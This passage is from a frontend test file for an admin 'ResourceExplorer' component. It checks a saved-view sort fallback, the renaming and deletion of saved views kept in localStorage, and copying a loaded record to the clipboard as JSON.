    await waitFor(() => expect(screen.getByText('Applied view “By payload”')).toBeTruthy());
    // The server ignores a heavy-column sort; the view falls back to the default.
    expect(listResource).toHaveBeenLastCalledWith(
      'widgets',
      expect.objectContaining({ sort: 'id', order: 'asc' }),
    );
  });

  it('renames and deletes a saved view', async () => {
    renderExplorer({ fixedResource: 'widgets' });
    await screen.findByRole('button', { name: 'Open record' });

    fireEvent.click(screen.getByRole('button', { name: 'Views' }));
    fireEvent.change(screen.getByLabelText('View name'), { target: { value: 'First' } });
    fireEvent.click(screen.getByRole('button', { name: 'Save' }));

    fireEvent.click(screen.getByRole('button', { name: 'Rename view First' }));
    fireEvent.change(screen.getByLabelText('Rename First'), { target: { value: 'Renamed' } });
    fireEvent.click(screen.getByRole('button', { name: 'Save name' }));
    expect(screen.getByRole('button', { name: 'Apply view Renamed' })).toBeTruthy();
    expect(JSON.parse(localStorage.getItem('admin:views:widgets') ?? '[]')[0].name).toBe('Renamed');

    fireEvent.click(screen.getByRole('button', { name: 'Delete view Renamed' }));
    fireEvent.click(screen.getByRole('button', { name: 'Delete' }));
    expect(screen.queryByRole('button', { name: 'Apply view Renamed' })).toBeNull();
    expect(localStorage.getItem('admin:views:widgets')).toBeNull();
  });
});

describe('ResourceExplorer copy row as JSON', () => {
  it('copies the loaded record to the clipboard', async () => {
    const writeText = vi.fn().mockResolvedValue(undefined);
    Object.defineProperty(navigator, 'clipboard', { value: { writeText }, configurable: true });
    renderExplorer({ fixedResource: 'widgets' });

    fireEvent.click(await screen.findByRole('button', { name: 'Open record' }));
    await screen.findByText('Heavy field: loaded');
    fireEvent.click(screen.getByRole('button', { name: 'Copy JSON' }));

    await waitFor(() =>
      expect(writeText).toHaveBeenCalledWith(
        JSON.stringify({ id: 'widget-1', heavy_payload: 'loaded' }, null, 2),
      ),
    );
    expect(await screen.findByText('Row copied as JSON')).toBeTruthy();
  });
});
